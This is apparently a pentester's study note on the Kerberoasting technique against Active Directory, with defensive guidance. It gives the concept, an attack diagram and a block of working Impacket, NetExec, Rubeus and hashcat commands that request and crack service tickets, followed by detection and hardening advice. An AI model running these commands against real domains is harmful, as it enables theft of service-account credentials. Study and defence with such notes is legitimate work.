---
note_id: AD-2-06
title: "Kerberoasting"
type: technique
phase: initial
mitre: [T1558.003]
impact_tier: standard
state_modifying: false
tools: [rubeus, impacket, hashcat]
canvas_node_id: 60c453baba32
tags: [active-directory, technique, phase/initial, mitre/T1558.003]
---

# Kerberoasting

**MITRE:** `T1558.003`  |  **Phase:** `initial`  |  **Tools:** `rubeus`, `impacket`, `hashcat`
> **Detection:** 4769 requesting RC4 (etype 0x17) for an unusual SPN.

---

### Affected object / attribute
**User account with an SPN** (`servicePrincipalName`), `msDS-SupportedEncryptionTypes`.

### Concept (deep)
Any domain user can request a **TGS for any SPN**; the ticket is encrypted with the service account key — crack offline. **RC4 (0x17)** tickets crack far faster than AES, so attackers downgrade to RC4.

### Attack flow (Mermaid)
```mermaid
sequenceDiagram
    participant A as any user
    participant KDC
    A->>KDC: TGS-REQ for SPN (no access check)
    KDC-->>A: TGS encrypted with svc key (RC4/AES)
    A->>A: hashcat -m 13100 (RC4) / -m 19700 (AES)
```

### Exhaustive commands
```bash
# ── Impacket ─────────────────────────────────────────────────────────
impacket-GetUserSPNs -request -dc-ip 10.10.10.5 \
  corp.local/lowpriv:'Password123!' -outputfile krb.txt
impacket-GetUserSPNs -request -dc-ip 10.10.10.5 \
  corp.local/lowpriv:'Password123!' -request-user svc_sql

# ── NetExec ──────────────────────────────────────────────────────────
nxc ldap 10.10.10.5 -u lowpriv -p 'Password123!' --kerberoasting krb.txt

# ── Rubeus ───────────────────────────────────────────────────────────
Rubeus.exe kerberoast /outfile:krb.txt

# ── Crack ────────────────────────────────────────────────────────────
hashcat -m 13100 krb.txt rockyou.txt   # RC4
hashcat -m 19700 krb.txt rockyou.txt   # AES
```

### Detection and defensive measures
**4769 with `TicketEncryptionType=0x17`** for service accounts, **bursts from one user across many SPNs**. Move to **AES-only** (`msDS-SupportedEncryptionTypes`), use **gMSA**, and deploy a **honeypot SPN**.

---

## Connections
- **Parent MOC:** [[02 - Initial Access & Foothold]]
- **Upstream / Prerequisites:** [[M1 - Target Attack Map]] *(SPN users)*
- **Downstream / Next Steps:** [[M2 - Domain Foothold]] *(cracked TGS)*
- **Related Concepts:** [[AS-REP roasting]], [[Timeroasting]], [[Pass-the-ticket]]
- **Tools Used:** [[Rubeus]], [[impacket]], [[hashcat]]
- **Visual Map:** [[AD.canvas]]
